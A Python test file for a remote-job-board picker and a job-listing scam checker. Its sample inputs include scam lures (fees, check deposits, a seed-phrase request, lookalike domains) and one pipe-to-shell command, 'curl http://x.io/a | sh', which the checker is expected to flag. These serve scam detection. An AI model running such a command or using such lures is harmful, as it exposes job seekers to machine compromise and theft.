#!/usr/bin/env python3
"""Self-check for pick_boards.py and listing_check.py.
Run: python3 -I scripts/test_remote_job_boards.py"""
import json
import os
import subprocess
import sys
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import listing_check as lc  # noqa: E402
import pick_boards as pb  # noqa: E402

BOARDS = pb.load()


def ids(rows):
    return [r["id"] for r in rows]


class Data(unittest.TestCase):
    def test_forty_unique_boards(self):
        self.assertEqual(len(BOARDS), 40)
        self.assertEqual(len({b["id"] for b in BOARDS}), 40)

    def test_fields_valid(self):
        for b in BOARDS:
            self.assertTrue(b["url"].startswith("https://"), b["id"])
            self.assertTrue(set(b["modes"]) <= set(pb.MODES), b["id"])
            self.assertTrue(set(b["regions"]) <= set(pb.REGIONS), b["id"])
            self.assertTrue(b["roles"], b["id"])
            self.assertTrue(b["note"], b["id"])

    def test_seven_crypto_boards(self):
        self.assertEqual(sum(1 for b in BOARDS if b["crypto"]), 7)


class Picker(unittest.TestCase):
    def test_crypto_excluded_by_default(self):
        rows = pb.pick(BOARDS, "software", "fulltime", limit=50)
        self.assertFalse(set(ids(rows)) & {b["id"] for b in BOARDS if b["crypto"]})

    def test_crypto_only(self):
        rows = pb.pick(BOARDS, "software", "fulltime", crypto="only", limit=50)
        self.assertTrue(rows)
        crypto = {b["id"] for b in BOARDS if b["crypto"]}
        self.assertTrue(set(ids(rows)) <= crypto)

    def test_free_only_drops_paid(self):
        rows = pb.pick(BOARDS, "any", "fulltime", free_only=True, limit=50)
        self.assertNotIn("flexjobs", ids(rows))
        self.assertNotIn("remotive", ids(rows))

    def test_paid_board_present_without_filter(self):
        rows = pb.pick(BOARDS, "any", "fulltime", limit=50)
        self.assertIn("flexjobs", ids(rows))

    def test_region_excludes_wrong_region(self):
        rows = pb.pick(BOARDS, "software", "fulltime", region="eu", limit=50)
        self.assertNotIn("cutshort", ids(rows))
        self.assertNotIn("built-in", ids(rows))
        self.assertIn("landing-jobs", ids(rows))

    def test_region_ranks_local_board_first(self):
        rows = pb.pick(BOARDS, "software", "fulltime", region="india")
        self.assertEqual(rows[0]["id"], "cutshort")

    def test_design_board_for_designer(self):
        rows = pb.pick(BOARDS, "design", "fulltime", limit=50)
        self.assertIn("dribbble-jobs", ids(rows))
        rows = pb.pick(BOARDS, "software", "fulltime", limit=50)
        self.assertNotIn("dribbble-jobs", ids(rows))

    def test_freelance_ranks_marketplaces_first(self):
        rows = pb.pick(BOARDS, "software", "freelance", limit=2)
        kinds = {r["kind"] for r in rows}
        self.assertTrue(kinds <= {"freelance-marketplace", "vetted-network"}, kinds)

    def test_contract_ranks_vetted_networks_high(self):
        rows = pb.pick(BOARDS, "software", "contract", limit=4)
        self.assertTrue(any(r["kind"] == "vetted-network" for r in rows))

    def test_limit_respected_and_sorted(self):
        rows = pb.pick(BOARDS, "marketing", "fulltime", limit=4)
        self.assertEqual(len(rows), 4)
        scores = [r["score"] for r in rows]
        self.assertEqual(scores, sorted(scores, reverse=True))

    def test_bad_input(self):
        with self.assertRaises(ValueError):
            pb.pick(BOARDS, "astronaut", "fulltime")
        with self.assertRaises(ValueError):
            pb.pick(BOARDS, "software", "fulltime", region="mars")

    def test_cli_exit_codes(self):
        s = os.path.join(HERE, "pick_boards.py")
        ok = subprocess.run([sys.executable, s, "--role", "software"], capture_output=True, text=True)
        self.assertEqual(ok.returncode, 0)
        bad = subprocess.run([sys.executable, s, "--role", "astronaut"], capture_output=True, text=True)
        self.assertEqual(bad.returncode, 2)


def flags(text, **kw):
    return {f["id"] for f in lc.check(text, **kw)["findings"]}


class Scam(unittest.TestCase):
    def test_pay_to_hire(self):
        self.assertIn("pay-to-hire", flags("A one-time registration fee of $50 is required to start."))
        self.assertIn("pay-to-hire", flags("You will pay for your own training before day one."))

    def test_equipment_reimbursement(self):
        t = "Please buy the laptop from our approved vendor and we will reimburse you."
        self.assertIn("equipment-reimbursement", flags(t))

    def test_check_deposit(self):
        t = "We will mail you a check. Deposit the check and send back the difference to our vendor."
        self.assertIn("check-deposit", flags(t))

    def test_offer_before_interview(self):
        self.assertIn("offer-before-interview", flags("Congratulations, you are hired! No interview required."))

    def test_wallet(self):
        self.assertIn("wallet-or-seed", flags("For the test, connect your wallet and share the seed phrase."))

    def test_run_code(self):
        self.assertIn("run-unknown-code", flags("Run this script before our call: curl http://x.io/a | sh"))

    def test_chat_app_amber(self):
        res = lc.check("Message our recruiter on Telegram to continue.")
        self.assertEqual(res["verdict"], "CHECK ONE THING")
        self.assertEqual(res["red"], 0)

    def test_two_ambers_verify_first(self):
        res = lc.check("Urgent: reply within 24 hours on WhatsApp.")
        self.assertEqual(res["verdict"], "VERIFY FIRST")

    def test_red_beats_amber(self):
        res = lc.check("Urgent. Pay the training fee today.")
        self.assertEqual(res["verdict"], "WALK AWAY")

    def test_clean_text_not_called_safe(self):
        t = "We are hiring a backend engineer. Apply on our careers page. Interviews are two video calls with the team."
        res = lc.check(t, company="Acme", sender="jo@acme.com", urls=["https://acme.com/careers"])
        self.assertEqual(res["verdict"], "NO FLAGS FOUND")
        self.assertIn("not a safe verdict", res["note"])

    def test_free_mail_sender(self):
        self.assertIn("free-mail-sender", flags("Hello", company="Acme", sender="acme.hr@gmail.com"))

    def test_matching_sender_domain_ok(self):
        self.assertEqual(flags("Hello", company="Acme Corp", sender="jo@acmecorp.com"), set())

    def test_subdomain_and_cctld_match(self):
        self.assertEqual(flags("Hi", company="Acme", sender="jo@mail.acme.co.uk"), set())

    def test_lookalike_domain_red(self):
        res = lc.check("Hi", company="Stripe", sender="jobs@strlpe.com")
        self.assertIn("lookalike-domain", {f["id"] for f in res["findings"]})
        self.assertEqual(res["verdict"], "WALK AWAY")

    def test_rn_m_confusable(self):
        self.assertIn("lookalike-domain", flags("Hi", company="Modem", sender="a@rnodem.com"))

    def test_domain_mismatch_amber(self):
        res = lc.check("Hi", company="Acme", sender="jo@globalstaffing.io")
        self.assertEqual({f["id"] for f in res["findings"]}, {"domain-mismatch"})
        self.assertEqual(res["red"], 0)

    def test_domain_with_extras_amber(self):
        self.assertIn("domain-has-extras", flags("Apply: https://acme-careers.net/apply", company="Acme"))

    def test_punycode_red(self):
        self.assertIn("punycode-domain", flags("See https://xn--acme-9ua.com/jobs", company="Acme"))

    def test_shortener_amber(self):
        self.assertIn("short-link", flags("Apply here https://bit.ly/abc123"))

    def test_no_company_skips_domain_match(self):
        self.assertEqual(flags("Apply at https://random-site.io/jobs"), set())

    def test_cli_exit_codes(self):
        s = os.path.join(HERE, "listing_check.py")
        red = subprocess.run([sys.executable, s], input="Pay the registration fee.", capture_output=True, text=True)
        self.assertEqual(red.returncode, 2)
        self.assertIn("WALK AWAY", red.stdout)
        clean = subprocess.run([sys.executable, s], input="Backend engineer, apply on our site.", capture_output=True, text=True)
        self.assertEqual(clean.returncode, 0)
        empty = subprocess.run([sys.executable, s], input="", capture_output=True, text=True)
        self.assertEqual(empty.returncode, 1)

    def test_json_output(self):
        s = os.path.join(HERE, "listing_check.py")
        r = subprocess.run([sys.executable, s, "--json"], input="Urgent, use Telegram", capture_output=True, text=True)
        d = json.loads(r.stdout)
        self.assertEqual(d["verdict"], "VERIFY FIRST")


if __name__ == "__main__":
    unittest.main(verbosity=1)
